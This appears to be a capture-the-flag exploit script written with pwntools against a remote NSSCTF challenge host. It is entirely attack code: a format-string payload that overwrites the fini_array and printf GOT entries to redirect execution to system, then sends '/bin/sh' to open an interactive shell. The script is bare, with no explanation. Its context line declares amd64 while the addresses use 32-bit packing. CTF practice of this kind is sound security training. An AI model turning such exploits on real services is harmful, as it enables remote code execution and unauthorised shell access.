from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')

io = remote("node5.anna.nssctf.cn", 21963)

main = 0x8048534
system_plt = 0x80483D0
printf_got = 0x804989C
fini_array=0x804979C

payload = b"%2052c%15$hn%16$hn%31692c%17$hn%356c%18$hnaa"
payload += p32(fini_array+2) + p32(printf_got+2) + p32(printf_got) + p32(fini_array)

io.recv()
io.sendline(payload)
io.recv()
io.sendline(b'/bin/sh')
io.interactive()